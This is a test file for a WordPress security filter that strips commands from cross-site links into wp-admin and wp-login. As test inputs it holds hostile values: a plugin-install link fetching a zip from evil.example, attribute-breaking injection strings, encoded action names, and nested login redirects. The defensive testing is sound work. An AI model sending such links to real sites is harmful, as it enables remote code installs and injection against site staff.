/** A link from outside may open a page of wp-admin for staff, but it must not do anything there */
import { describe, expect, it } from 'vitest';
import { AJAX, STAFF, STORE, expectPass, expectStop, log } from './support/store.js';

const PLUGINS = '/wp-admin/admin.php?page=avada-plugins';
const INSTALL = PLUGINS + '&avada-install=install-plugin&plugin=a&plugin_source=https%3A%2F%2Fevil.example%2Fa.zip';
const LOGIN = '/wp-login.php?redirect_to=';
const encode = encodeURIComponent;

function comingFrom(site) {
  return { ...STAFF, 'sec-fetch-site': site };
}

describe('a link from outside that gives a command to wp-admin', () => {
  it.each([
    ['another website', 'cross-site'],
    ['the webmail of the store', 'same-site'],
    ['a mail program or a bookmark', 'none'],
  ])('opens the page without the command: %s', async (_, site) => {
    const { status, headers } = await expectStop('admin-link', INSTALL, { headers: comingFrom(site) });
    expect(status).toBe(302);
    expect(headers.get('location')).toBe(STORE + PLUGINS);
    expect(log.warnings.at(-1).field).toBe('avada-install');
    await expectPass(PLUGINS, { headers: comingFrom(site) });
  });

  it.each([
    ['action', '/wp-admin/plugins.php?action=deactivate&plugin=a', '/wp-admin/plugins.php'],
    ['action for an entry', '/wp-admin/admin.php?page=a&action=delete&id=5', '/wp-admin/admin.php?page=a&id=5'],
    [
      'second action',
      '/wp-admin/edit.php?action=edit&action2=trash&post%5B%5D=1',
      '/wp-admin/edit.php?action=edit&post%5B%5D=1',
    ],
    ['action given twice', '/wp-admin/post.php?post=1&action=edit&action=x', '/wp-admin/post.php?post=1&action=edit'],
    ['list', '/wp-admin/?pys%5Bcore%5D%5Ba%5D=1', '/wp-admin/'],
    ['encoded name', '/wp-admin/admin.php?page=a&%64elete=1', '/wp-admin/admin.php?page=a'],
    ['name with an unusual character', '/wp-admin/admin.php?page=a&%C3%A4=1', '/wp-admin/admin.php?page=a'],
    ['list with an unusual character', '/wp-admin/admin.php?page=a&post%5B%C3%A4%5D=1', '/wp-admin/admin.php?page=a'],
    ['encoded path', '/wp-admin/admin%2Ephp?page=a&delete=1', '/wp-admin/admin%2Ephp?page=a'],
    ['secret code of WordPress that is only made up', '/wp-admin/?page=a&_wpnonce=1', '/wp-admin/?page=a'],
    [
      'text that breaks out of the page',
      '/wp-admin/post.php?post=1&action=edit&lang=x%22+title%3Dx',
      '/wp-admin/post.php?post=1&action=edit',
    ],
    ['the same with more encoding', '/wp-admin/admin.php?page=a&tab=%2527x', '/wp-admin/admin.php?page=a'],
    [
      'page of WooCommerce that obeys other sites',
      '/wp-admin/admin.php?page=wc-admin&path=%2Fcustomize-store%2Fassembler-hub',
      '/wp-admin/admin.php?page=wc-admin',
    ],
    ['the same on the login page', '/wp-login.php?wp_lang=x%3C%21%3E&action=register', '/wp-login.php?action=register'],
    ['the same in the name of a field', '/wp-login.php?x%60=1', '/wp-login.php'],
  ])('can hide nothing: %s', async (_, path, page) => {
    const { headers } = await expectStop('admin-link', path, { headers: comingFrom('cross-site') });
    expect(headers.get('location')).toBe(STORE + page);
    await expectPass(page, { headers: comingFrom('cross-site') });
  });

  it('is cut before the login page can lead to it', async () => {
    const { headers } = await expectStop('admin-link', INSTALL, { headers: { 'sec-fetch-site': 'cross-site' } });
    expect(headers.get('location')).toBe(STORE + PLUGINS);
  });

  it.each([
    ['full address', STORE + INSTALL, STORE + PLUGINS],
    ['address without the domain', INSTALL, STORE + PLUGINS],
    ['address without https', STORE.replace('https', 'http') + INSTALL, STORE + PLUGINS],
    [
      'characters that WordPress removes',
      STORE + INSTALL.replace('wp-admin', 'wp-{ad\nmin'),
      STORE + '/wp-%7Badmin/admin.php?page=avada-plugins',
    ],
    ['background request', STORE + AJAX + '?action=a', STORE + '/wp-admin/'],
    ['background request in another folder', STORE + '/blog' + AJAX + '?action=a', STORE + '/wp-admin/'],
    ['login page in the login page', STORE + LOGIN + encode(INSTALL), STORE + LOGIN + encode(STORE + PLUGINS)],
  ])('cannot hide in the address behind the login page: %s', async (_, target, page) => {
    const path = `/wp-login.php?reauth=1&redirect_to=${encode(target)}`;
    const { headers } = await expectStop('admin-link', path, { headers: comingFrom('cross-site') });
    expect(headers.get('location')).toBe(`${STORE}/wp-login.php?reauth=1&redirect_to=${encode(page)}`);
    expect(log.warnings.at(-1).field).toBe('redirect_to');
    await expectPass(`/wp-login.php?reauth=1&redirect_to=${encode(page)}`, { headers: comingFrom('cross-site') });
  });
});

describe('a link from outside that only shows something', () => {
  it.each([
    ['order in a mail of WooCommerce', '/wp-admin/post.php?post=12&action=edit'],
    ['the same in new versions', '/wp-admin/admin.php?page=wc-orders&action=edit&id=12'],
    ['report of WooCommerce', '/wp-admin/admin.php?page=wc-admin&path=%2Fanalytics%2Foverview'],
    [
      'list of orders',
      '/wp-admin/edit.php?post_type=shop_order&post_status=wc-processing&paged=2&orderby=date&order=desc',
    ],
    ['settings', '/wp-admin/admin.php?page=wc-settings&tab=checkout&section=cod'],
    ['comment in a mail of WordPress', '/wp-admin/comment.php?action=approve&c=5'],
    ['new mail address of the site', '/wp-admin/options.php?adminhash=abc'],
    ['new mail address of an account', '/wp-admin/profile.php?newuseremail=abc'],
    [
      'answer of a login at Google',
      '/wp-admin/options-general.php?page=postman&code=4%2F0A&state=x&scope=a%20b&authuser=0&prompt=consent',
    ],
    ['picture in the media library', '/wp-admin/upload.php?mode=grid&item=5'],
    ['address that staff type when a snippet of WPCode has locked them out', '/wp-admin/?wpcode-safe-mode=1'],
    ['address that staff type to look for updates', '/wp-admin/update-core.php?force-check=1'],
    ['start page', '/wp-admin/'],
    ['login page', '/wp-login.php'],
    ['login page for a page of wp-admin', LOGIN + encode(STORE + '/wp-admin/post.php?post=12&action=edit')],
    ['login page for a page of the store', LOGIN + encode(STORE + '/my-account/?a=1')],
    ['login page with another website, where WordPress does not go', LOGIN + encode('https://evil.example' + INSTALL)],
    ['login page with an address that nobody can open', LOGIN + encode('https://')],
    ['lost password', '/wp-login.php?action=rp&key=abc&login=ann'],
    ['login page in another language', '/wp-login.php?wp_lang=zh_TW'],
  ])('%s', async (_, path) => {
    await expectPass(path, { headers: comingFrom('cross-site') });
  });
});

describe('a command from a page of wp-admin', () => {
  it.each([
    ['new browser', comingFrom('same-origin')],
    ['old browser, which does not say where a request comes from', STAFF],
  ])('%s', async (_, headers) => {
    await expectPass('/wp-admin/plugins.php?action=deactivate&plugin=a&_wpnonce=1', { headers });
    await expectPass(LOGIN + encode(STORE + INSTALL), { headers });
  });
});
